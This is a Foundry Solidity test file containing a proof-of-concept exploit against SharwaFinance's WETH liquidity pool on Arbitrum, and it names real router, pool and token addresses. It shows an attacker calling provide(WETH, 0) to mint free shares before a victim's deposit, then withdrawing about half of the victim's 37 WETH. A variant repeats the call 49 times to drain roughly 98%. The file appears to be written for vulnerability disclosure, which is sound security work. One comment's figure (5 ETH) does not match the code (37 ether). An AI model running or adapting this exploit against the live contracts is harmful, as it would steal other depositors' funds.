// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Test.sol";

interface IRouter {
    function provide(address token, uint256 amount) external;
    function withdraw(address token, uint256 poolTokenAmount) external;
    function provideETH() external payable;
}

interface IWETH { function deposit() external payable; }

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
}

/**
 * PoC fork (Arbitrum, bloc 536954561) — SharwaFinance LiquidityPool (norekt)
 *
 * Bug: LiquidityPool.provide(amount) mints a flat 1e18 shares whenever
 * getTotalLiquidity() == 0, WITHOUT requiring amount > 0.
 * The WETH pool (0xE798...) is empty at the fork block. Any user can call
 * OneClickLiquidityPoolRouter.provide(WETH, 0) -> OneClickLiquidityPool.provide()
 * (has PROTOCOL_ROUTER_ROLE) -> pool.provide(0) -> mints 1e18 shares to the caller.
 *
 * Attacker ends up with 1e18 shares for 0 tokens. The next depositor (victim)
 * also gets only 1e18 shares (flat branch), so depositShare = 2e18 while all
 * liquidity comes from the victim. Attacker redeems the free half.
 *
 * Zero vm.store, zero capital deal for the attacker (only 5 ETH given to the
 * victim so a deposit exists in the fork).
 */
contract ProvideZeroTest is Test {
    IRouter constant ROUTER = IRouter(0x0F190621972CeCCAdD6ae41B93CABF567C8D5AdD);
    address constant OC = 0x401C02A877256de1968524A4BafEC71b915De6Ac; // OneClickLiquidityPool
    address constant WETH = 0x82aF49447D8a07e3bd95BD0d56f35241523fBab1;
    address constant POOL = 0xE79826F7e7813c306e11095929e023F8FdbBFec3; // WETH LiquidityPool

    address attacker = address(0xBEEF);
    address victim = address(0xB0B);

    function setUp() public {
        vm.createSelectFork("https://arbitrum-one.public.blastapi.io", 536954561);
    }

    function test_provideZeroInflation() public {
        // sanity: pool is empty
        (bool ok0, bytes memory d0) = POOL.staticcall(abi.encodeWithSignature("getTotalLiquidity()"));
        require(ok0, "gtl fail");
        assertEq(abi.decode(d0, (uint256)), 0, "pool must be empty at fork block");

        // 1) attacker (no funds) gets 1e18 LP shares for free
        vm.prank(attacker);
        ROUTER.provide(WETH, 0);
        uint256 shares = IERC20(POOL).balanceOf(attacker);
        emit log_named_uint("attacker shares after provide(WETH, 0)", shares);
        assertEq(shares, 1e18, "should get 1e18 flat shares");

        // The attacker's provide(0) also called approve(pool, 0) from the
        // OneClickLiquidityPool, wiping the max WETH allowance. So the victim
        // uses the ERC20 path provide(token, amount), which re-approves.
        // 2) victim makes a normal deposit of 5 WETH through the same router
        vm.deal(victim, 37 ether);
        vm.startPrank(victim);
        IWETH(WETH).deposit{value: 37 ether}();
        IERC20(WETH).approve(OC, 37 ether);
        ROUTER.provide(WETH, 37 ether);
        vm.stopPrank();

        uint256 victimShares = IERC20(POOL).balanceOf(victim);
        emit log_named_uint("victim shares for 37 ETH", victimShares);
        assertEq(victimShares, 1e18, "victim gets flat 1e18 shares too");

        // 3) attacker redeems its free shares
        vm.startPrank(attacker);
        IERC20(POOL).approve(OC, shares);
        ROUTER.withdraw(WETH, shares);
        vm.stopPrank();

        uint256 wethProfit = IERC20(WETH).balanceOf(attacker);
        emit log_named_uint("attacker WETH profit", wethProfit);
        assertGt(wethProfit, 18 ether, "attacker steals half of the victim deposit");
        assertApproxEqAbs(wethProfit, 18.5 ether, 1e12);
    }

    /// Variante : l'attaquant empile N provide(0) avant le dépôt (depositShare = N*1e18)
    /// -> la victime ne reçoit toujours que 1e18 shares -> l'attaquant rafle N/(N+1) du dépôt.
    function test_manyProvideZeroNearlyDrainsDeposit() public {
        vm.startPrank(attacker);
        for (uint256 i = 0; i < 49; i++) ROUTER.provide(WETH, 0);
        vm.stopPrank();
        uint256 shares = IERC20(POOL).balanceOf(attacker);
        emit log_named_uint("attacker shares after 49 x provide(WETH, 0)", shares);
        assertEq(shares, 49e18, "49 flat mints");

        vm.deal(victim, 37 ether);
        vm.startPrank(victim);
        IWETH(WETH).deposit{value: 37 ether}();
        IERC20(WETH).approve(OC, 37 ether);
        ROUTER.provide(WETH, 37 ether);
        vm.stopPrank();
        assertEq(IERC20(POOL).balanceOf(victim), 1e18, "victim still gets 1e18 shares");

        vm.startPrank(attacker);
        IERC20(POOL).approve(OC, shares);
        ROUTER.withdraw(WETH, shares);
        vm.stopPrank();
        uint256 p = IERC20(WETH).balanceOf(attacker);
        emit log_named_uint("attacker WETH profit (after 49 x provide(0))", p);
        assertApproxEqAbs(p, (37 ether * 49) / 50, 1e12); // 36.26 WETH
    }
}
